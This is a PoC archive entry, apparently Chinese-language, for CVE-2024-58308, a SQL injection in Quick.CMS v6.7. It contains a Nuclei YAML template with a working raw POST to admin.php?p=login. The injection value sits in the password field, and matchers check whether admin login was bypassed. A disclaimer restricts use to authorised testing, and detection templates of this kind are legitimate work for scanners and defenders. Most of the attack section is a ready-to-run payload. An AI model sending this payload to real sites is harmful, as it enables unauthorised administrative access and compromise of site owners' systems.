---
title: 'quick-cms-sqli: Quick.CMS v6.7 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: opensolution
product: Quick.CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/quick-cms-sqli.yaml
biupoc_url: https://poc.biu.life/ti/EKiu8rxv7pXAoZ6WE0dHW5Uvk3hItp8Nn32kwSwsFdlkFl2Yh4AnnRo_gB9Qdvz5qPx09LXw10fj3UgXi6rEVsV41w
references:
- https://www.exploit-db.com/exploits/51910
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/quick-cms-sqli.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2024-58308
- https://www.vulncheck.com/advisories/quickcms-sql-injection-authentication-bypass-via-admin-login
- https://github.com/advisories/GHSA-xrmh-cph2-4343
- https://cve.imfht.com/detail/CVE-2024-58308
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/quick-cms-sqli.yaml
- https://www.cvedetails.com/cve/CVE-2024-58308/
- https://sploitus.com/exploit?id=EDB-ID:51967
- https://stack.watch/product/opensolution/quick-cms/
---

# quick-cms-sqli: Quick.CMS v6.7 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EKiu8rxv7pXAoZ6WE0dHW5Uvk3hItp8Nn32kwSwsFdlkFl2Yh4AnnRo_gB9Qdvz5qPx09LXw10fj3UgXi6rEVsV41w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Quick.CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Quick.CMS version 6.7 suffers from a remote SQL injection vulnerability that allows for authentication bypass.

## PoC

```yaml
id: quick-cms-sqli

info:
  name: Quick.CMS v6.7 - SQL Injection
  author: s4e-io
  severity: high
  description: |
    Quick.CMS version 6.7 suffers from a remote SQL injection vulnerability that allows for authentication bypass.
  reference:
    - https://packetstormsecurity.com/files/177657/Quick.CMS-6.7-SQL-Injection.html
    - https://www.exploit-db.com/exploits/51910
  classification:
    cpe: cpe:2.3:a:opensolution:quick.cms:*:*:*:*:*:*:*:*
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    vendor: opensolution
    product: quick.cms
    fofa-query: body="Quick.Cms v6.7"
  tags: packetstorm,quickcms,sqli,cms,vuln

http:
  - raw:
      - |
        POST /admin.php?p=login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        sEmail=test%40test.net&sPass=%27+or+1%5D%2500&bAcceptLicense=1&iAcceptLicense=true

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Log out</a>"
          - "Settings</a>"
          - "Plugins</a>"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100d0cf8f82ee0f4e2e81479b765d3da7351b3e714a1c3ec43edf8018d57d00cc750220559048246f369e3e4a357858dbf1cb28d685fa1066f24c87eb2ad9c27e1fc3d0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_quick-cms-sqli-quick-cms-v6-7-sql-injection.yaml`](../../pocs/2025/2025_quick-cms-sqli-quick-cms-v6-7-sql-injection.yaml)


## 参考链接

- https://www.exploit-db.com/exploits/51910
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/quick-cms-sqli.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2024-58308
- https://www.vulncheck.com/advisories/quickcms-sql-injection-authentication-bypass-via-admin-login
- https://github.com/advisories/GHSA-xrmh-cph2-4343
- https://cve.imfht.com/detail/CVE-2024-58308
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/quick-cms-sqli.yaml
- https://www.cvedetails.com/cve/CVE-2024-58308/
- https://sploitus.com/exploit?id=EDB-ID:51967
- https://stack.watch/product/opensolution/quick-cms/
